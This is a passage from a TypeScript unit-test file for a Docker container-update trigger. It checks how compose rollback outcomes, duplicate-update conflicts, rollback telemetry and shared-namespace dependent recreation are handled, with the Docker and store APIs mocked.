        mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
      }
    });

    test('marks operation rolled-back when compose reports a successful rollback outcome', async () => {
      const storeContainer = await import('../../../store/container.js');
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(
        new Error('compose refresh failed after replacement start'),
        {
          composeRollbackOutcome: {
            status: 'rolled-back',
            phase: 'rolled-back',
            rollbackReason: 'compose_runtime_refresh_failed',
            lastError: 'compose refresh failed after replacement start',
            attemptedImage: 'library/nginx:2.0.0@sha256:beef',
          },
        },
      );
      const run = vi.fn().mockRejectedValue(composeRollbackError);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({
        id: 'compose-container-id',
        name: 'web',
        result: { digest: 'sha256:bad-target' },
      });
      (storeContainer.getContainer as ReturnType<typeof vi.fn>).mockReturnValueOnce(container);
      (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-1',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-1',
          }),
        ).rejects.toThrow('compose refresh failed');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-rollback-1', {
          status: 'rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
          lastError: 'compose refresh failed after replacement start',
        });
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-compose-rollback-1',
          expect.objectContaining({ status: 'failed' }),
        );
        expect(storeContainer.updateContainer).toHaveBeenCalledTimes(1);
        const saved = (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mock.calls[0][0];
        expect(saved.updateRollback).toMatchObject({
          targetDigest: 'sha256:beef',
          reason: 'compose_runtime_refresh_failed',
          lastError: 'compose refresh failed after replacement start',
        });
        expect(saved.updateRollback.recordedAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('marks operation failed with a rollback-failed phase when compose reports a failed rollback', async () => {
      const storeContainer = await import('../../../store/container.js');
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(
        new Error('compose refresh failed after replacement start'),
        {
          composeRollbackOutcome: {
            status: 'rollback-failed',
            phase: 'rollback-failed',
            rollbackReason: 'compose_runtime_refresh_failed',
            lastError: 'restoring the previous compose image failed',
          },
        },
      );
      const run = vi.fn().mockRejectedValue(composeRollbackError);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({
        id: 'compose-container-id',
        name: 'web',
        result: { digest: 'sha256:bad-target' },
      });
      (storeContainer.getContainer as ReturnType<typeof vi.fn>).mockReturnValueOnce(container);
      (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-failed-1',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-failed-1',
          }),
        ).rejects.toThrow('compose refresh failed');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-rollback-failed-1', {
          status: 'failed',
          phase: 'rollback-failed',
          rollbackReason: 'compose_runtime_refresh_failed',
          lastError: 'restoring the previous compose image failed',
        });
        // A failed rollback leaves the container in an unknown state, so the
        // rolled-back marker must not be persisted: the update-eligibility gate
        // reads it to decide the target is known-bad and blocks the retry.
        expect(storeContainer.updateContainer).not.toHaveBeenCalled();
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-compose-rollback-failed-1',
          expect.objectContaining({ status: 'expired' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('persists an empty rollback reason when the compose outcome omits one', async () => {
      const storeContainer = await import('../../../store/container.js');
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(new Error('compose refresh failed'), {
        composeRollbackOutcome: {
          status: 'rolled-back',
          phase: 'rolled-back',
          lastError: 'compose refresh failed after replacement start',
        },
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(composeRollbackError) };
      const container = createTriggerContainer({
        id: 'compose-container-id',
        name: 'web',
        result: { digest: 'sha256:bad-target' },
      });
      (storeContainer.getContainer as ReturnType<typeof vi.fn>).mockReturnValueOnce(container);
      (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-no-reason',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-no-reason',
          }),
        ).rejects.toThrow('compose refresh failed');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-rollback-no-reason', {
          status: 'rolled-back',
          phase: 'rolled-back',
          lastError: 'compose refresh failed after replacement start',
        });
        const saved = (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mock.calls[0][0];
        expect(saved.updateRollback.reason).toBe('');
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('drops a blank rollback reason from a rollback-failed terminal patch', async () => {
      const storeContainer = await import('../../../store/container.js');
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(new Error('compose refresh failed'), {
        composeRollbackOutcome: {
          status: 'rollback-failed',
          phase: 'rollback-failed',
          rollbackReason: '   ',
          lastError: 'restoring the previous compose image failed',
        },
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(composeRollbackError) };
      const container = createTriggerContainer({ id: 'compose-container-id', name: 'web' });
      (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-failed-blank',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-failed-blank',
          }),
        ).rejects.toThrow('compose refresh failed');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-rollback-failed-blank', {
          status: 'failed',
          phase: 'rollback-failed',
          lastError: 'restoring the previous compose image failed',
        });
        expect(storeContainer.updateContainer).not.toHaveBeenCalled();
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('skips rollback-state persistence when the operation carries no container id', async () => {
      const storeContainer = await import('../../../store/container.js');
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(new Error('compose refresh failed'), {
        composeRollbackOutcome: {
          status: 'rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
        },
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(composeRollbackError) };
      const container = createTriggerContainer({ id: undefined, name: 'web' });
      (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-no-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-no-container-id',
          }),
        ).rejects.toThrow('compose refresh failed');

        // The outcome carries no lastError, so the terminal patch falls back to
        // the thrown error's own message.
        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-compose-rollback-no-container-id',
          {
            status: 'rolled-back',
            phase: 'rolled-back',
            rollbackReason: 'compose_runtime_refresh_failed',
            lastError: 'compose refresh failed',
          },
        );
        expect(storeContainer.updateContainer).not.toHaveBeenCalled();
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('tolerates an executor with no rollback-state persistence dependency', async () => {
      const storeContainer = await import('../../../store/container.js');
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const originalPersistRollbackState = docker.containerUpdateExecutor.persistRollbackState;
      const composeRollbackError = Object.assign(new Error('compose refresh failed'), {
        composeRollbackOutcome: {
          status: 'rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
          lastError: '   ',
        },
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(composeRollbackError) };
      docker.containerUpdateExecutor.persistRollbackState = undefined;
      const container = createTriggerContainer({ id: 'compose-container-id', name: 'web' });
      (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-no-persist',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-no-persist',
          }),
        ).rejects.toThrow('compose refresh failed');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-rollback-no-persist', {
          status: 'rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
          lastError: 'compose refresh failed',
        });
        expect(storeContainer.updateContainer).not.toHaveBeenCalled();
      } finally {
        docker.containerUpdateExecutor.persistRollbackState = originalPersistRollbackState;
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('does not hold back the version of a cancelled compose update', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(new Error('Cancelled by operator'), {
        composeRollbackOutcome: {
          status: 'rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
        },
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(composeRollbackError) };
      const container = createTriggerContainer({ id: 'compose-container-id', name: 'web' });
      const persist = vi.spyOn(docker.containerUpdateExecutor, 'persistRollbackState');
      mockGetOperationById.mockReturnValue({
        id: 'op-compose-cancelled',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'rollback-started',
        cancelRequested: true,
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-compose-cancelled' }),
        ).rejects.toThrow('Cancelled by operator');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-cancelled', {
          status: 'rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
          lastError: 'Cancelled by operator',
        });
        expect(persist).not.toHaveBeenCalled();
      } finally {
        persist.mockRestore();
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('keeps duplicate-style failure failed when only another agent has a recent success', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const docker404Error = Object.assign(new Error('No such container: web'), {
        statusCode: 404,
      });
      const run = vi.fn().mockRejectedValue(docker404Error);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web', agent: 'agent-B', watcher: 'local' });

      mockGetOperationById.mockReturnValue({
        id: 'op-404-agent-b-1',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
        containerIdentityKey: 'agent-B::local::web',
      });
      // With the single identityKey signature there is no filter object to branch
      // on inside the store call; the mock instead does exact identityKey equality,
      // the way the real SQL lookup does. A recent success recorded under agent-A's
      // identity must not match a lookup keyed by agent-B's identity.
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockImplementation(
        (identityKey) =>
          identityKey === 'agent-B::local::web'
            ? undefined
            : { id: 'prev-agent-a', containerName: 'web', status: 'succeeded' },
      );
      mockHasOtherActiveOperationByContainerIdentity.mockReturnValue(false);

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-404-agent-b-1' }),
        ).rejects.toThrow('No such container');

        expect(mockGetRecentTerminalSucceededOperationByContainerIdentity).toHaveBeenCalledWith(
          'agent-B::local::web',
          expect.any(Number),
        );
        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-404-agent-b-1',
          expect.objectContaining({ status: 'failed' }),
        );
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-404-agent-b-1',
          expect.objectContaining({ status: 'expired' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
        mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
      }
    });

    test('ignores a compose rollback outcome with an unrecognized status', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const composeRollbackError = Object.assign(new Error('compose refresh failed'), {
        composeRollbackOutcome: {
          status: 'partially-rolled-back',
          phase: 'rolled-back',
          rollbackReason: 'compose_runtime_refresh_failed',
          lastError: 'compose refresh failed after replacement start',
        },
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(composeRollbackError) };
      const container = createTriggerContainer({ id: 'compose-container-id', name: 'web' });

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-rollback-unknown',
        containerId: 'compose-container-id',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-rollback-unknown',
          }),
        ).rejects.toThrow('compose refresh failed');

        // An outcome status the mapper doesn't recognize must not be guessed at:
        // the operation terminalizes through the ordinary failure path instead.
        expect(mockMarkOperationTerminal).toHaveBeenCalledWith('op-compose-rollback-unknown', {
          status: 'failed',
          phase: 'failed',
          lastError: 'compose refresh failed',
        });
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('passes a controller-owned operation containerIdentityKey (no agent segment) straight through to the duplicate-update lookup', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const docker404Error = Object.assign(new Error('No such container: web'), {
        statusCode: 404,
      });
      docker.updateLifecycleExecutor = { run: vi.fn().mockRejectedValue(docker404Error) };
      const container = createTriggerContainer({ name: 'web', watcher: 'local' });

      mockGetOperationById.mockReturnValue({
        id: 'op-404-controller-1',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
        containerIdentityKey: '::local::web',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-404-controller-1' }),
        ).rejects.toThrow('No such container');

        expect(mockGetRecentTerminalSucceededOperationByContainerIdentity).toHaveBeenCalledWith(
          '::local::web',
          expect.any(Number),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('marks operation failed when lifecycle throws "no longer exists" but NO recent success', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const noLongerExistsError = new Error(
        'Unable to refresh compose service web because container web no longer exists',
      );
      const run = vi.fn().mockRejectedValue(noLongerExistsError);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web' });

      mockGetOperationById.mockReturnValue({
        id: 'op-compose-genuine-fail-1',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
      });
      // No recent success — genuine failure
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, {
            operationId: 'op-compose-genuine-fail-1',
          }),
        ).rejects.toThrow('no longer exists');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-compose-genuine-fail-1',
          expect.objectContaining({ status: 'failed' }),
        );
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-compose-genuine-fail-1',
          expect.objectContaining({ status: 'expired' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });

    test('marks operation failed for a genuine error (pull failure) even when a recent success exists', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const pullError = new Error('pull denied: repository does not exist or may require auth');
      const run = vi.fn().mockRejectedValue(pullError);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web' });

      mockGetOperationById.mockReturnValue({
        id: 'op-pull-fail-outer-1',
        containerName: 'web',
        status: 'in-progress',
        phase: 'pulling',
      });
      // Recent success present but this is not a duplicate-style error
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue({
        id: 'prev-op',
        containerName: 'web',
        status: 'succeeded',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-pull-fail-outer-1' }),
        ).rejects.toThrow('pull denied');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-pull-fail-outer-1',
          expect.objectContaining({ status: 'failed' }),
        );
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-pull-fail-outer-1',
          expect.objectContaining({ status: 'expired' }),
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
        mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
      }
    });

    test('marks operation expired when 409 arrives while the winning update is still active and no success row exists yet (issue #421 race)', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const conflict409Error = Object.assign(new Error('Container update already in progress'), {
        response: { status: 409 },
      });
      const run = vi.fn().mockRejectedValue(conflict409Error);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web', agent: 'agent-A', watcher: 'local' });

      mockGetOperationById.mockReturnValue({
        id: 'op-409-race-loser',
        containerName: 'web',
        status: 'in-progress',
        phase: 'prepare',
        containerIdentityKey: 'agent-A::local::web',
      });
      // No recent succeeded op yet — the winner is still in flight
      mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
      // But another active operation exists for the same container+identity
      mockHasOtherActiveOperationByContainerIdentity.mockReturnValue(true);

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-409-race-loser' }),
        ).rejects.toThrow('already in progress');

        expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
          'op-409-race-loser',
          expect.objectContaining({ status: 'expired' }),
        );
        expect(mockMarkOperationTerminal).not.toHaveBeenCalledWith(
          'op-409-race-loser',
          expect.objectContaining({ status: 'failed' }),
        );
        // Confirm operation.id was passed as the exclusion
        expect(mockHasOtherActiveOperationByContainerIdentity).toHaveBeenCalledWith(
          'agent-A::local::web',
          'op-409-race-loser',
        );
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
        mockGetRecentTerminalSucceededOperationByContainerIdentity.mockReturnValue(undefined);
        mockHasOtherActiveOperationByContainerIdentity.mockReturnValue(false);
      }
    });

    test('does not re-terminalize an op already marked expired by an inner handler (e.g. ContainerUpdateExecutor rename catch)', async () => {
      const originalUpdateLifecycleExecutor = docker.updateLifecycleExecutor;
      const docker404Error = Object.assign(new Error('No such container: web'), {
        statusCode: 404,
      });
      const run = vi.fn().mockRejectedValue(docker404Error);
      docker.updateLifecycleExecutor = { run };
      const container = createTriggerContainer({ name: 'web' });

      // The inner rename-catch already set status to 'expired'
      mockGetOperationById.mockReturnValue({
        id: 'op-inner-expired-1',
        containerName: 'web',
        status: 'expired',
        phase: 'expired',
      });

      try {
        await expect(
          docker.runContainerUpdateLifecycle(container, { operationId: 'op-inner-expired-1' }),
        ).rejects.toThrow('No such container');

        // The outer wrapper MUST NOT call markOperationTerminal again
        expect(mockMarkOperationTerminal).not.toHaveBeenCalled();
      } finally {
        docker.updateLifecycleExecutor = originalUpdateLifecycleExecutor;
      }
    });
  });

  test('getRollbackConfig should delegate to rollbackMonitor', () => {
    const originalRollbackMonitor = docker.rollbackMonitor;
    const getConfig = vi.fn().mockReturnValue({
      autoRollback: true,
      rollbackWindow: 45_000,
      rollbackInterval: 2_000,
    });
    docker.rollbackMonitor = { getConfig };
    const container = createTriggerContainer();

    try {
      const result = docker.getRollbackConfig(container);

      expect(getConfig).toHaveBeenCalledWith(container, undefined);
      expect(result).toEqual({
        autoRollback: true,
        rollbackWindow: 45_000,
        rollbackInterval: 2_000,
      });
    } finally {
      docker.rollbackMonitor = originalRollbackMonitor;
    }
  });

  test('maybeStartAutoRollbackMonitor should delegate to rollbackMonitor', async () => {
    const originalRollbackMonitor = docker.rollbackMonitor;
    const start = vi.fn().mockResolvedValue(undefined);
    docker.rollbackMonitor = { start };
    const dockerApi = { any: 'docker' };
    const container = createTriggerContainer();
    const rollbackConfig = {
      autoRollback: true,
      rollbackWindow: 60_000,
      rollbackInterval: 5_000,
    };
    const logContainer = createMockLog('info', 'warn', 'debug');

    try {
      await docker.maybeStartAutoRollbackMonitor(
        dockerApi,
        container,
        rollbackConfig,
        logContainer,
      );

      expect(start).toHaveBeenCalledWith(dockerApi, container, rollbackConfig, logContainer);
    } finally {
      docker.rollbackMonitor = originalRollbackMonitor;
    }
  });
});

describe('additional direct wrapper coverage', () => {
  test('isContainerNotFoundError should handle empty, status, and message-based inputs', () => {
    expect(docker.isContainerNotFoundError(undefined)).toBe(false);
    expect(docker.isContainerNotFoundError('no such container as primitive')).toBe(false);
    expect(docker.isContainerNotFoundError({ statusCode: 404 })).toBe(true);
    expect(docker.isContainerNotFoundError({ status: 404 })).toBe(true);
    expect(docker.isContainerNotFoundError({ message: 'No such container: abc' })).toBe(true);
    expect(docker.isContainerNotFoundError({ reason: 'No such container: def' })).toBe(true);
    expect(docker.isContainerNotFoundError({ json: { message: 'No such container: ghi' } })).toBe(
      true,
    );
    expect(docker.isContainerNotFoundError({ json: { message: 404 } })).toBe(false);
    expect(docker.isContainerNotFoundError({ message: 'something else' })).toBe(false);
  });

  test('registry resolver wrapper methods should delegate to registryResolver', () => {
    const originalResolver = docker.registryResolver as any;
    const getStateSpy = vi.spyOn(registryStore, 'getState').mockReturnValue({} as any);
    docker.registryResolver = {
      normalizeRegistryHost: vi.fn().mockReturnValue('normalized-host'),
      buildRegistryLookupCandidates: vi.fn().mockReturnValue(['a', 'b']),
      isRegistryManagerCompatible: vi.fn().mockReturnValue(true),
      createAnonymousRegistryManager: vi.fn().mockReturnValue({ name: 'anon' }),
      resolveRegistryManager: vi.fn().mockReturnValue({ name: 'resolved' }),
    } as any;

    try {
      expect(docker.normalizeRegistryHost('docker.io')).toBe('normalized-host');
      expect(docker.buildRegistryLookupCandidates({ name: 'nginx' } as any)).toEqual(['a', 'b']);
      expect(docker.isRegistryManagerCompatible({} as any, { withDigest: true })).toBe(true);
      expect(docker.createAnonymousRegistryManager({} as any, {} as any)).toEqual({ name: 'anon' });
      expect(
        docker.resolveRegistryManager({ image: { registry: { name: 'hub' } } } as any, {} as any),
      ).toEqual({ name: 'resolved' });
    } finally {
      getStateSpy.mockRestore();
      docker.registryResolver = originalResolver;
    }
  });

  test('recordRollbackTelemetry should normalize reasons and map info outcome', () => {
    const rollbackCounterInc = vi.fn();
    mockGetRollbackCounter.mockReturnValue({ inc: rollbackCounterInc });
    const recordRollbackAuditSpy = vi
      .spyOn(docker, 'recordRollbackAudit')
      .mockImplementation(() => {
        return undefined as any;
      });
    const container = { name: 'web', image: { name: 'nginx' } } as any;

    docker.recordRollbackTelemetry({
      container,
      outcome: 'info',
      reason: '',
      details: 'missing reason',
    });
    docker.recordRollbackTelemetry({
      container,
      outcome: 'info',
      reason: '!!!',
      details: 'sanitized reason',
    });
    docker.recordRollbackTelemetry({
      container,
      outcome: 'success',
      reason: 'manual',
      details: 'success reason',
    });
    docker.recordRollbackTelemetry({
      container,
      outcome: 'error',
      reason: 'manual',
      details: 'error reason',
    });

    expect(rollbackCounterInc).toHaveBeenNthCalledWith(
      1,
      expect.objectContaining({
        outcome: 'info',
        reason: 'unspecified',
      }),
    );
    expect(rollbackCounterInc).toHaveBeenNthCalledWith(
      2,
      expect.objectContaining({
        outcome: 'info',
        reason: 'unspecified',
      }),
    );
    expect(recordRollbackAuditSpy).toHaveBeenNthCalledWith(
      1,
      container,
      'info',
      'missing reason',
      undefined,
      undefined,
    );
    expect(recordRollbackAuditSpy).toHaveBeenNthCalledWith(
      2,
      container,
      'info',
      'sanitized reason',
      undefined,
      undefined,
    );
    expect(recordRollbackAuditSpy).toHaveBeenNthCalledWith(
      3,
      container,
      'success',
      'success reason',
      undefined,
      undefined,
    );
    expect(recordRollbackAuditSpy).toHaveBeenNthCalledWith(
      4,
      container,
      'error',
      'error reason',
      undefined,
      undefined,
    );
    recordRollbackAuditSpy.mockRestore();
  });

  test('stopAndRemoveContainer should stop then remove when running and auto-remove is disabled', async () => {
    const stopSpy = vi.spyOn(docker, 'stopContainer').mockResolvedValue();
    const removeSpy = vi.spyOn(docker, 'removeContainer').mockResolvedValue();
    const waitSpy = vi.spyOn(docker, 'waitContainerRemoved').mockResolvedValue();

    await docker.stopAndRemoveContainer(
      {} as any,
      { State: { Running: true }, HostConfig: { AutoRemove: false } } as any,
      { name: 'c1', id: 'id-1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    expect(stopSpy).toHaveBeenCalledTimes(1);
    expect(removeSpy).toHaveBeenCalledTimes(1);
    expect(waitSpy).not.toHaveBeenCalled();
  });

  test('stopAndRemoveContainer should wait for auto-removal when AutoRemove is enabled', async () => {
    const stopSpy = vi.spyOn(docker, 'stopContainer').mockResolvedValue();
    const removeSpy = vi.spyOn(docker, 'removeContainer').mockResolvedValue();
    const waitSpy = vi.spyOn(docker, 'waitContainerRemoved').mockResolvedValue();

    await docker.stopAndRemoveContainer(
      {} as any,
      { State: { Running: false }, HostConfig: { AutoRemove: true } } as any,
      { name: 'c1', id: 'id-1' } as any,
      createMockLog('info', 'warn', 'debug'),
    );

    expect(stopSpy).not.toHaveBeenCalled();
    expect(removeSpy).not.toHaveBeenCalled();
    expect(waitSpy).toHaveBeenCalledTimes(1);
  });

  describe('shared namespace dependents', () => {
    const dependentSpec = {
      Id: 'dep-id',
      Name: '/app',
      Image: 'sha256:running',
      Config: { Image: 'repo/app:1' },
      State: { Running: true },
      HostConfig: { NetworkMode: 'container:old-owner' },
    } as any;
    const followingHostConfig = { NetworkMode: 'container:new-owner' };

    function createDependentApi(taggedImageId = 'sha256:running') {
      const oldContainer = {
        rename: vi.fn().mockResolvedValue(undefined),
        start: vi.fn().mockResolvedValue(undefined),
      };
      return {
        oldContainer,
        dockerApi: {
          getContainer: vi.fn(() => oldContainer),
          getImage: vi.fn(() => ({ inspect: vi.fn().mockResolvedValue({ Id: taggedImageId }) })),
        } as any,
      };
    }

    test('recreateSharedNamespaceDependents delegates to the dependents walker with a recreate callback', async () => {
      const inspectDependent = vi.fn().mockResolvedValue(dependentSpec);
      const dockerApi = {
        listContainers: vi.fn().mockResolvedValue([{ Id: 'dep-id' }]),
        getContainer: vi.fn((identifier: string) => ({
          inspect:
            identifier === 'vpn'
              ? vi.fn().mockResolvedValue({ Id: 'new-owner', Name: '/vpn', HostConfig: {} })
              : inspectDependent,
        })),
      } as any;
      const recreateSpy = vi
        .spyOn(docker, 'recreateSharedNamespaceDependent')
        .mockRejectedValue(new Error('create failed'));
      const auditSpy = vi.spyOn(docker, 'recordAudit').mockReturnValue(undefined as never);
      const logContainer = createMockLog('info', 'warn', 'debug');
      const container = { name: 'vpn', watcher: 'local', image: { name: 'vpn' } } as any;

      const failures = await docker.recreateSharedNamespaceDependents(
        dockerApi,
        'old-owner',
        'vpn',
        logContainer,
        { container },
      );

      expect(recreateSpy).toHaveBeenCalledWith(
        dockerApi,
        dependentSpec,
        followingHostConfig,
        logContainer,
      );
      expect(failures).toEqual(['Unable to recreate app (create failed)']);
      expect(auditSpy).toHaveBeenCalledWith(
        'container-update',
        container,
        'error',
        expect.stringContaining('Unable to recreate app (create failed)'),
      );
    });

    test('recreateSharedNamespaceDependents records no audit entry on success or without a container', async () => {
      const dockerApi = {
        listContainers: vi.fn().mockResolvedValue([]),
        getContainer: vi.fn(() => ({
          inspect: vi.fn().mockResolvedValue({ Id: 'new-owner', Name: '/vpn', HostConfig: {} }),
        })),
      } as any;
      const auditSpy = vi.spyOn(docker, 'recordAudit').mockReturnValue(undefined as never);

      await expect(
        docker.recreateSharedNamespaceDependents(
          dockerApi,
          'old-owner',
          'vpn',
          createMockLog('info', 'warn', 'debug'),
        ),
      ).resolves.toEqual([]);
      dockerApi.listContainers.mockRejectedValue(new Error('list failed'));
      await docker.recreateSharedNamespaceDependents(
        dockerApi,
        'old-owner',
        'vpn',
        createMockLog('info', 'warn', 'debug'),
      );

      expect(auditSpy).not.toHaveBeenCalled();
    });

    test('recreateSharedNamespaceDependent renames, stops, recreates and removes the old dependent', async () => {
      const { dockerApi, oldContainer } = createDependentApi();
      const stopSpy = vi.spyOn(docker, 'stopContainer').mockResolvedValue();
      const removeSpy = vi.spyOn(docker, 'removeContainer').mockResolvedValue();
      const cloneSpy = vi.spyOn(docker, 'cloneContainer').mockReturnValue({} as any);
      const createSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue({} as any);
      const startSpy = vi.spyOn(docker, 'startContainer').mockResolvedValue();

      await docker.recreateSharedNamespaceDependent(
        dockerApi,
        dependentSpec,
        followingHostConfig,
        createMockLog('info', 'warn', 'debug'),
      );

      expect(oldContainer.rename).toHaveBeenCalledWith({
        name: expect.stringMatching(/^app-old-/),
      });
      expect(stopSpy).toHaveBeenCalledTimes(1);
      expect(cloneSpy).toHaveBeenCalledWith(
        expect.objectContaining({ HostConfig: followingHostConfig }),
        'repo/app:1',
        expect.anything(),
      );
      expect(createSpy).toHaveBeenCalledTimes(1);
      expect(startSpy).toHaveBeenCalledTimes(1);
      expect(removeSpy).toHaveBeenCalledWith(
        oldContainer,
        expect.stringMatching(/^app-old-/),
        'dep-id',
